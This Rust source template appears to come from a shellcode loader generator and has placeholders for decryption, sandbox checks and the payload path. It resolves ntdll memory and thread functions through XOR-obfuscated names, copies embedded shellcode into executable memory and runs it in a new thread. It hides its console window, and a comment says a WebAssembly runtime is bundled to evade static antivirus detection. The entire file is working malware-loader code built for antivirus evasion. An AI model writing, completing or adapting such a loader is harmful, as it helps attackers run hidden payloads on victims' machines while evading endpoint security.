#![windows_subsystem = "windows"]
#![allow(non_snake_case, non_camel_case_types)]

use std::ffi::CString;
use std::include_bytes;
use windows_sys::{
    core::PCSTR,
    Win32::Foundation::HANDLE,
    Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress},
};
use wasmtime::*;

{{IMPORTS}}

{{SANDBOX_IMPORTS}}

{{DECRYPTION_FUNCTION}}

// NT API function type definitions
type NT_ALLOCATE_VIRTUAL_MEMORY = unsafe extern "system" fn(
    ProcessHandle: HANDLE,
    BaseAddress: *mut *mut u8,
    ZeroBits: usize,
    Size: *mut usize,
    AllocationType: u32,
    Protect: u32,
) -> i32;

type NT_PROTECT_VIRTUAL_MEMORY = unsafe extern "system" fn(
    ProcessHandle: HANDLE,
    BaseAddress: *mut *mut u8,
    RegionSize: *mut usize,
    NewProtect: u32,
    OldProtect: *mut u32,
) -> i32;

type NT_CREATE_THREAD_EX = unsafe extern "system" fn(
    ThreadHandle: *mut HANDLE,
    DesiredAccess: u32,
    ObjectAttributes: *mut (),
    ProcessHandle: HANDLE,
    StartRoutine: usize,
    Argument: *mut u8,
    CreateFlags: u32,
    ZeroBits: usize,
    StackSize: usize,
    MaximumStackSize: usize,
    AttributeList: *mut (),
) -> i32;

const STATUS_SUCCESS: i32 = 0;
const MEM_COMMIT_NT: u32 = 0x00001000;
const MEM_RESERVE_NT: u32 = 0x00002000;
const PAGE_READWRITE: u32 = 0x04;
const PAGE_EXECUTE_READWRITE: u32 = 0x40;
const THREAD_ALL_ACCESS: u32 = 0x1F03FF;
const INFINITE: u32 = 0xFFFFFFFF;

// WaitForSingleObject and CreateThread from kernel32
#[link(name = "kernel32")]
extern "system" {
    fn WaitForSingleObject(hObject: HANDLE, dwMilliseconds: u32) -> u32;
    fn CreateThread(
        lpThreadAttributes: *mut (),
        dwStackSize: usize,
        lpStartAddress: usize,
        lpParameter: *mut (),
        dwCreationFlags: u32,
        lpThreadId: *mut u32,
    ) -> HANDLE;
}

// Obfuscated NT API function names
const K: u8 = {{API_KEY}};
const OBF_NT_ALLOCATE_VIRTUAL_MEMORY: &[u8] = &{{OBF_NT_ALLOCATE_VIRTUAL_MEMORY}};
const OBF_NT_PROTECT_VIRTUAL_MEMORY: &[u8] = &{{OBF_NT_PROTECT_VIRTUAL_MEMORY}};
const OBF_NT_CREATE_THREAD_EX: &[u8] = &{{OBF_NT_CREATE_THREAD_EX}};

fn r(d: &[u8]) -> Vec<u8> {
    d.iter().map(|b| b ^ K).collect()
}

unsafe fn g(n: &[u8]) -> *const () {
    let h = GetModuleHandleA(b"ntdll\0".as_ptr() as PCSTR);
    let s = r(n);
    let c_name = CString::new(s).unwrap();
    // SAFETY: We know GetProcAddress returns a function pointer that we can transmute
    let func_ptr: *const () = std::mem::transmute(GetProcAddress(h, c_name.as_ptr() as PCSTR));
    func_ptr
}

fn inject_shellcode_nt(shellcode: &[u8]) {
    unsafe {
        let current_process: HANDLE = -1isize as HANDLE;
        
        let f_alloc: NT_ALLOCATE_VIRTUAL_MEMORY = std::mem::transmute(g(OBF_NT_ALLOCATE_VIRTUAL_MEMORY));
        let f_protect: NT_PROTECT_VIRTUAL_MEMORY = std::mem::transmute(g(OBF_NT_PROTECT_VIRTUAL_MEMORY));
        let f_create_thread: NT_CREATE_THREAD_EX = std::mem::transmute(g(OBF_NT_CREATE_THREAD_EX));
        
        let mut base: *mut u8 = std::ptr::null_mut();
        let mut size: usize = shellcode.len();
        
        // Allocate memory
        let status = f_alloc(
            current_process,
            &mut base,
            0,
            &mut size,
            MEM_COMMIT_NT | MEM_RESERVE_NT,
            PAGE_READWRITE,
        );
        
        if status != STATUS_SUCCESS {
            return;
        }
        
        // Copy shellcode
        std::ptr::copy_nonoverlapping(
            shellcode.as_ptr(),
            base,
            shellcode.len(),
        );
        
        // Protect memory
        let mut old_protect: u32 = 0;
        let mut region_size = shellcode.len();
        let status = f_protect(
            current_process,
            &mut base,
            &mut region_size,
            PAGE_EXECUTE_READWRITE,
            &mut old_protect,
        );
        
        if status != STATUS_SUCCESS {
            return;
        }
        
        // Create thread
        let mut thread_handle: HANDLE = std::ptr::null_mut();
        let status = f_create_thread(
            &mut thread_handle,
            THREAD_ALL_ACCESS,
            std::ptr::null_mut(),
            current_process,
            base as usize,
            std::ptr::null_mut(),
            0,
            0,
            0,
            0,
            std::ptr::null_mut(),
        );
        
        if status == STATUS_SUCCESS && !thread_handle.is_null() {
            WaitForSingleObject(thread_handle, INFINITE);
        }
    }
}

fn main() {
    {{SANDBOX}}

    let buf = include_bytes!({{PATH_TO_SHELLCODE}});
    let mut vec: Vec<u8> = buf.to_vec();

    {{MAIN}}

    // Initialize WebAssembly runtime (evasion technique)
    // The presence of wasmtime in the binary helps evade static AV detection
    let engine = Engine::default();
    let _store = Store::new(&engine, ());
    
    // Inject the decrypted shellcode using NT APIs
    inject_shellcode_nt(&vec);
}

{{DLL_MAIN}}
